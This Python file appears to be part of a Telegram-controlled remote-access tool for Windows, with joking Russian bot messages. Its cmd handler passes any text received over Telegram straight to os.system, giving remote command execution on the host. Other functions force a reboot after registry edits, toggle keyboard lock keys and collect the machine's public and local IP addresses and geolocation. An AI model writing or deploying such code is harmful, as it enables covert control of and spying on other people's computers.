from connect import conn
from telebot import types
import telebot
import os
import pyautogui
import time
import random
import getpass
import ctypes
import requests
import socket
import netifaces
import ipinfo
import sys

Vindus_control_bot = conn.Vindus_control_bot
get_user = getpass.getuser()

class hard_cl:

    @Vindus_control_bot.message_handler(func=lambda message: message.chat.id in waiting_for_cmd_reply)
    def cmd(message):

        Vindus_control_bot.send_message(message.chat.id, "хачара cmd")
        cmd=None
        cmd = message.text
        waiting_for_cmd_reply.add(message.chat.id)
        if (cmd!='cmd👨🏻‍💻'):
            os.system(f'{cmd}')
            Vindus_control_bot.send_message(message.chat.id, "хачара сделал своё дело")
            waiting_for_cmd_reply.remove(message.chat.id)
            Vindus_control_bot.send_message(message.chat.id, "хи-хи-ха-ха")

    def Flip(message):
        markup = types.ReplyKeyboardMarkup(resize_keyboard=True)
        btn5 = types.KeyboardButton('🇷🇺 flip_active')
        btn6 = types.KeyboardButton('🇷🇺 flip_disable')
        btn7 = types.KeyboardButton('🇷🇺 security')
        btn2 = types.KeyboardButton('назад!')

        markup.add(btn2)
        markup.add(btn7)
        markup.add(btn5, btn6)

        Vindus_control_bot.send_message(message.from_user.id, "выбран ПЕРЕВЁРТЫШНЫЙ режим", reply_markup=markup)

    def Flip_Active(message):

        os.system('reg add "HKEY_CURRENT_USER\Software\Microsoft\Windows\CurrentVersion\ImmersiveShell" /ve /t REG_SZ /d 1 /f')
        os.system('reg add "HKEY_CURRENT_USER\Software\Microsoft\Windows\CurrentVersion\ImmersiveShell" /v TabletMode /t REG_DWORD /d 1 /f')
        os.system('shutdown /r')
        Vindus_control_bot.send_message(message.from_user.id, "Active")

    def Flip_Disable(message):

        os.system('reg add "HKEY_CURRENT_USER\Software\Microsoft\Windows\CurrentVersion\ImmersiveShell" /ve /t REG_SZ /d 0 /f')
        os.system('reg add "HKEY_CURRENT_USER\Software\Microsoft\Windows\CurrentVersion\ImmersiveShell" /v TabletMode /t REG_DWORD /d 0 /f')
        Vindus_control_bot.send_message(message.from_user.id, "Disable")



    @Vindus_control_bot.message_handler(func=lambda message: message.chat.id in waiting_for_keyboard_single_reply)
    def keyboard(message):

        otvet = types.InlineKeyboardMarkup(row_width=1)
        button1 = types.InlineKeyboardButton("capslock", callback_data='capslock')
        button2 = types.InlineKeyboardButton("numlock", callback_data='numlock')
        button3 = types.InlineKeyboardButton("scrolllock", callback_data='scrolllock')
        otvet.add(button1)
        otvet.add(button2)
        otvet.add(button3)
        
        Vindus_control_bot.send_message(message.chat.id, "Выбирай)", reply_markup=otvet)

    @Vindus_control_bot.callback_query_handler(func=lambda call: True)
    def callback_single(call):
        VK_CAPITAL = 0x14  # Caps Lock
        VK_NUMLOCK = 0x90 # Num Lock
        VK_SCROLL = 0x91  # Scroll Lock

        def toggle_keyboard_light(vk_code):
            """'Попытка переключения состояния индикатора.'"""
            state = user32.GetKeyState(vk_code)
            # Переключение состояния.  Логика может быть другой в зависимости от Windows
            user32.keybd_event(vk_code, 0, 0, 0)  # Нажатие клавиши
            user32.keybd_event(vk_code, 0, 2, 0)  # Отпускание клавиши
        user32 = ctypes.windll.user32

        try:
            if call.message:
                if call.data == "capslock":
                    toggle_keyboard_light(VK_CAPITAL)
                if call.data == "numlock":
                    toggle_keyboard_light(VK_NUMLOCK)
                if call.data == "scrolllock":
                    toggle_keyboard_light(VK_SCROLL)

        except Exception as e:
                print(repr(e))




    def get_geo(message):
        r = requests.get(r'http://jsonip.com')
        # r = requests.get(r'https://ifconfig.co/json')
        ip= r.json()['ip']
        
        public_ip = format(ip)

        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.connect(("8.8.8.8", 80))
        
        local_ip = s.getsockname()[0]
        s.close()

        print(public_ip, local_ip)

        try:
            response = requests.get(url = f'http://ip-api.com/json/{public_ip}').json()
            print(response)
        except:
            print('fail')

        









waiting_for_keyboard_single_reply = set()

waiting_for_cmd_reply = set()

